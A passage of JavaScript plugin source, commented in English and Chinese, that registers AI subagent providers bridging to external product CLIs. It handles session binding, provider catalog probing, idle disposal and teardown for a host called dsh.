      // manager composes the child itself (applyChildComposition) and never
      // consults this flag.
      capabilities: PROVIDER_CAPABILITIES,
      // Declaring `continuable: true` is the whole 0.3.0 seam: the host composes
      // the child itself via `manager.startLocal` and never calls back into the
      // provider (`.../dsh-subagent lib/index.js:3381-3390`). The remote product
      // session is therefore created in the `agent/created` listener below,
      // which runs after the child exists but before its first prompt is queued.
      continuable: true,
      async start(request) {
        // 乐观注册的 provider 可能已在后台 --version 验证中失败：宿主直接调用
        // start() 时必须明确拒绝，而不是拉起一个已知不可用的 CLI。
        assertProviderAvailable(providerName)
        const cwd = parentCwd(request.parent)
        const task = taskText(request)
        const remote = await bridge.create(cwd)
        try {
          const out = await bridge.submit(remote, task, request.signal, cwd, request.productSettings)
          const id = `${providerName}-${Date.now().toString(36)}-${++seq}`
          return {
            id,
            localAgent: undefined,
            result: Promise.resolve({
              output: [{ type: 'text', text: out.text }],
              stopReason: out.stopReason,
            }),
            async dispose() {
              await bridge.dispose(remote).catch(() => {})
            },
          }
        } catch (error) {
          await bridge.dispose(remote).catch(() => {})
          throw error
        }
      },
      // LEGACY (dsh 0.2.x only): hosts up to 0.2.3-alpha.4 select the
      // continuable path by the PRESENCE of this method and call it before the
      // child exists (`startLocalNamed` → `prepare({sessionId: childId, cwd,
      // …})`). dsh 0.3.0-rc.1 removed it from `SubagentProvider` and routes on
      // `continuable: true` instead, so on 0.3.x this is dead code that the
      // host never calls — the binding then comes from the `agent/created`
      // listener below. Both paths funnel through `bindContinuableChild`, and
      // that listener skips a child that is already bound, so a host can
      // never bind the same child twice. Remove once 0.2.x support is dropped
      // (scripts/check-host-compat.mjs warns about it on a 0.3.x host).
      async prepareContinuable(request) {
        assertProviderAvailable(providerName)
        // 0.2.x hands the resolved child directory in `request.cwd`; fall back to
        // the parent's cwd for older 0.1.x hosts that omitted it.
        const cwd = request.cwd || parentCwd(request.parent)
        const parentSessionId = request.parent && request.parent.session ? request.parent.session.id : null
        await bindContinuableChild({
          childId: request.sessionId,
          product: providerName,
          bridge,
          cwd,
          parentSessionId,
          bindings,
          persistRemote,
          emitBoundConfigOptions,
        })
        return { seed: [] }
      },
    }
    ctx.subagents.registerProvider(provider)
  }

  // ── shared tool dependencies ────────────────────────────────────────────────
  const roles = createRoleLibrary(cfg.rolesDir || defaultRolesDir())
  const availableProviders = Object.keys(bridges)
  const state = { activeChildren: 0 }
  const maxConcurrent = Math.max(1, Number(cfg.maxConcurrentChildren) || 8)
  const deps = {
    bindings, MARKER, recoverRemoteSessionId,
    bridges, availability, providers, roles,
    registry, persistRemote, cancelDispose,
    foldProgress, foldTrace, foldTokenUsage,
    state, maxConcurrent, availableProviders,
    closedChildren, // v0.5.3(C)：reconnect 守卫
    clearRoundRejected, // v0.5.5：回合级拒绝记忆清理
    emitBoundConfigOptions, // v0.6.0：恢复路径绑定后透出 configOptions
    submitFailureGrades: cfg.submitFailureGrades, // v0.7.3：提交失败分级覆盖（lib/submit-failure.js）
    // v0.7.4：换档交接模式 / 等待上限（随 submit-failed 事件下发给编排层）。
    // 默认 notify-then-auto：发唤醒信号等主代理 agent_failover，超时由编排层自动换档。
    failoverMode: FAILOVER_MODES.has(cfg.failoverMode) ? cfg.failoverMode : 'notify-then-auto',
    notifyWaitMs: Number.isFinite(cfg.notifyWaitMs) && cfg.notifyWaitMs > 0 ? cfg.notifyWaitMs : 90000,
  }

  registerProductSubmit(ctx, deps)
  registerProductDelegate(ctx, deps)
  registerProductRoles(ctx, deps)
  registerSubagentProgress(ctx, deps)
  registerProductWait(ctx, deps)
  registerProductAgents(ctx, deps)

  // ── provider 级模型/effort 目录（v0.6.0） ──────────────────────────────────
  // ACP 拿不到"无会话清单"，所以这里用一条建完就弃的会话探测一次，把结果落盘
  // 成跨插件数据面（$DSH_HOME/data/dsh-plugin-product-subagents/provider-catalog.json）：
  // 编排层选中产品即可填下拉，不必先建 child。探测**不传** permissionHandler
  // （否则会走宿主交互审批、产生 permission-pending 噪声并 fail-closed）。
  // 路径固定为 $DSH_HOME/data/dsh-plugin-product-subagents/：消费方按同一路径硬编码
  // 读取，所以这里不提供目录覆盖，配了也只提示一次、绝不静默分叉。
  if (cfg.providerCatalogDir) {
    console.warn('product-subagents: providerCatalogDir 已不再支持（provider-catalog.json 是跨插件契约，路径固定）；忽略该配置')
  }
  const catalog = createProviderCatalog()
  const availableAcpProviderNames = () => Object.keys(providers).filter(
    (name) => providers[name].type === 'acp' && availability[name] && availability[name].registered,
  )
  const acpCatalogNames = availableAcpProviderNames()
  const prober = createProviderProber({
    catalog,
    providers,
    defaultNames: acpCatalogNames,
    ttlMs: Number(cfg.providerCatalogTtlMs) || DEFAULT_TTL_MS,
    timeoutMs: Number(cfg.providerProbeTimeoutMs) || DEFAULT_PROBE_TIMEOUT_MS,
    onUpdated: ({ providers: written }) => {
      // 每次缓存写完后发（失败也发：消费方读该条目的 error 字段）
      try { ctx.emit?.('product-subagents/provider-catalog-updated', { providers: written, at: Date.now() }) } catch { /* 忽略 */ }
    },
  })
  // 可用性异步验证：缓存命中零进程；未命中/过期时对 PATH 存在的 provider
  // 串行后台 `--version`（默认 10s 超时，可配 availabilityProbeTimeoutMs），
  // 确定性失败更新 availability 并发事件；瞬态超时不写负缓存。
  // 目录探测（启动或显式请求）必须等验证落定，并在触发时重新过滤失败项，
  // 避免冷启动同时拉起 `--version` 与 ACP 探测会话、或探测未验证的乐观名称。
  let availabilityReady = Promise.resolve(availability)
  if (availabilityMonitor.pendingNames().length > 0) {
    availabilityReady = availabilityMonitor.verifyPending().catch((error) => {
      console.warn(`product-subagents: CLI 可用性异步验证失败（不影响已注册 provider）: ${error && error.message ? error.message : error}`)
      return availability
    })
  }
  const requestProbe = (names, { cwd, reason } = {}) => {
    const requested = Array.isArray(names) ? names : availableAcpProviderNames()
    return availabilityReady
      .then(() => {
        const targets = requested.filter(
          (name) => typeof name === 'string' && name && availability[name]?.registered !== false,
        )
        if (targets.length === 0) return null
        return prober.probe(targets, { cwd, reason })
      })
      .catch((error) => {
        console.warn(`product-subagents: provider 目录探测失败（不影响委派链路）: ${error && error.message ? error.message : error}`)
      })
  }
  try {
    ctx.on('product-subagents/probe-provider', (payload) => {
      const provider = payload && typeof payload.provider === 'string' && payload.provider ? payload.provider : null
      const cwd = payload && typeof payload.cwd === 'string' && payload.cwd ? payload.cwd : undefined
      void requestProbe(provider ? [provider] : null, { cwd, reason: (payload && payload.reason) || 'request' })
    })
  } catch (err) {
    console.warn(`product-subagents: probe-provider 订阅失败: ${err.message}`)
  }
  // 启动探测（v0.7.32 懒化）：热/过期缓存启动都不自动探（避免启动期拉起外部
  // CLI）；仅 providerProbeOnStart === true 显式刷新过期项，或目录为空（首次
  // 安装）时延迟 1.5–3s（含 jitter）后台串行探一次。false 完全关闭。
  const startupTimers = []
  const plan = planStartupProbe({
    catalog,
    names: acpCatalogNames,
    onStart: cfg.providerProbeOnStart,
    staleNames: () => prober.staleNames(acpCatalogNames),
  })
  if (plan.probe.length > 0) {
    const timer = setTimeout(() => { void requestProbe(plan.probe, { reason: plan.reason }) }, plan.delayMs)
    timer.unref?.()
    startupTimers.push(timer)
  }
  // ── continuable binding (dsh >= 0.3.0) ─────────────────────────────────────
  // 0.3.0 removed `SubagentProvider.prepareContinuable()`: a `continuable: true`
  // provider is composed by the host (`startActivation` → `manager.startLocal`),
  // so there is no provider callback between "child decided" and "first prompt
  // queued". This serial listener is that moment:
  //   create session + subagent/descriptor → agent/created (serial, awaited,
  //   throwing fails creation) → startLocal queues the first prompt.
  // Recognition is descriptor-based: the host writes
  // `subagent/descriptor {version:3, mode, provider, label}` during child setup
  // (before this event), and only this plugin's providers are registered under
  // their own names, so a descriptor naming one of `bridges` is our child.
  //
  // Failure policy: rethrow. `agents.create()` rolls the partial child back and
  // product_delegate reports the error; a silently unbound child would instead
  // die much later with an opaque product_submit error. Children whose binding
  // cannot be established by design (e.g. created outside product_delegate) are
  // not silently degraded either — product_submit raises
  // PRODUCT_BRIDGE_NOT_READY (lib/continuable-binding.js).
  ctx.on('agent/created', async ({ agent } = {}) => {
    const session = agent && agent.session
    if (!session || !session.id) return
    // Already bound (startLocal never rebinds, but a replayed event must not
    // orphan the live remote session).
    if (bindings.has(session.id)) return
    // Cheap pre-filter before the log read: only subagent sessions can carry a
    // descriptor, so top-level sessions and other plugins' agents cost nothing.
    const header = session.header || {}
    if (header.origin !== 'subagent' || !header.parentSession) return
    const descriptor = await readSubagentDescriptor(session)
    if (!descriptor || descriptor.mode !== 'continuable') return
    const bridge = bridges[descriptor.provider]
    if (!bridge) return
    // 直接由宿主创建 continuable 子代理也必须受可用性验证结果约束。
    assertProviderAvailable(descriptor.provider)
    const cwd = header.cwd || process.cwd()
    const parentSessionId = header.parentSession || null
    await bindContinuableChild({
      childId: session.id,
      product: descriptor.provider,
      bridge,
      cwd,
      parentSessionId,
      bindings,
      persistRemote,
      emitBoundConfigOptions,
    })
  })

  // ── cross-plugin channel: post-create child settings ────────────────────────
  // The host no longer feeds the provider a request, so orchestration layers
  // (e.g. dsh-agent-dispatch's ACP agent routes) cannot forward per-agent
  // model/effort through it either. Expose a channel over the cordis event
  // bus instead (ctx properties are inject-gated, events are not): the
  // dispatcher emits after the delegation resolves — the binding already
  // exists by then, the same sequencing product_delegate relies on when it
  // writes bindings itself. Returns true when applied.
  ctx.on('product-subagents/apply-child-settings', (payload) => {
    const record = payload && payload.childId ? bindings.get(payload.childId) : undefined
    if (!record || !payload.settings || typeof payload.settings !== 'object') return false
    record.settings = payload.settings
    return true
  })

  // ── idle disposal: settle → schedule release (reuse cancels it) ────────────
  // The event is emitted per continuable Activation epoch, i.e. after every
  // completed turn of a leaf child. Scheduling (not immediate) disposal keeps
  // fast send_message continuation on the same remote session, while children
  // that stay idle for `idleTimeoutMs` release their processes/sessions.
  ctx.on('subagent/end', (info) => {
    if (info && info.id) {
      clearRoundRejected(info.id) // v0.5.5：回合结束，本轮拒绝记忆失效（新一轮可问）
      missingParentSessionIdWarned.delete(info.id) // v0.7.7：回合结束，warn 去重集清理
      // v0.6.2(M2)：回合结束而审批仍未决（用户直接关掉子代理会话/产品中止）→
      // 兑现为 deny 并清空。不清的话 isHumanWaitPending 永远命中，该 ACP 会话
      // 从此**永久豁免**看门狗无输出判定与空闲回收（lib/bridges/acp.js 的 watchdog、
      // 本文件 scheduleDispose 两个消费点），进程/会话泄漏到插件卸载为止。
      const stale = settleAllPending(info.id, 'deny')
      if (stale.length > 0) {
        console.warn(`product-subagents: child ${String(info.id).slice(0, 8)}… 回合结束时尚有 ${stale.length} 条权限请求未决 → 按拒绝兑现（${stale.join(', ')}）`)
      }
      if (bindings.has(info.id)) scheduleDispose(info.id)
      state.activeChildren = Math.max(0, state.activeChildren - 1)
    }
  })

  // v0.5.3(A)：agent-dispatch close → 立即 dispose 远程（不等待 idleTimeoutMs）。
  // 事件 payload: { childId, immediate: true }。close = 明确不再复用 → 立即终止
  // 远程 ACP 进程/会话。不可达时回退：至少 subagent/end 的 scheduleDispose 路径保留。
  ctx.on('product-subagents/child-closed', (payload) => {
    const childId = payload && payload.childId
    if (!childId) return
    closedChildren.add(childId)
    const record = bindings.get(childId)
    if (!record) return
    cancelDispose(childId)
    record.bridge.dispose(record.remote).catch(() => {})
    bindings.delete(childId)
    console.log(`product-subagents: child-closed 立即释放远程会话（childId=${String(childId).slice(0, 8)}…）`)
  })

  // ── plugin teardown: dispose every live remote session ─────────────────────
  ctx.effect(() => {
    return () => {
      // 先停掉所有定时器与后台探测，再收尾活动会话，避免卸载后继续拉起
      // `--version` / ACP 探测进程或写缓存/发事件。
      for (const timer of disposeTimers.values()) clearTimeout(timer)
      disposeTimers.clear()
      for (const timer of startupTimers) clearTimeout(timer)
      startupTimers.length = 0
      availabilityMonitor.cancel()
      prober.cancel()
      for (const record of bindings.values()) {
        record.bridge.dispose(record.remote).catch(() => {})
      }
      bindings.clear()
    }
  })
}
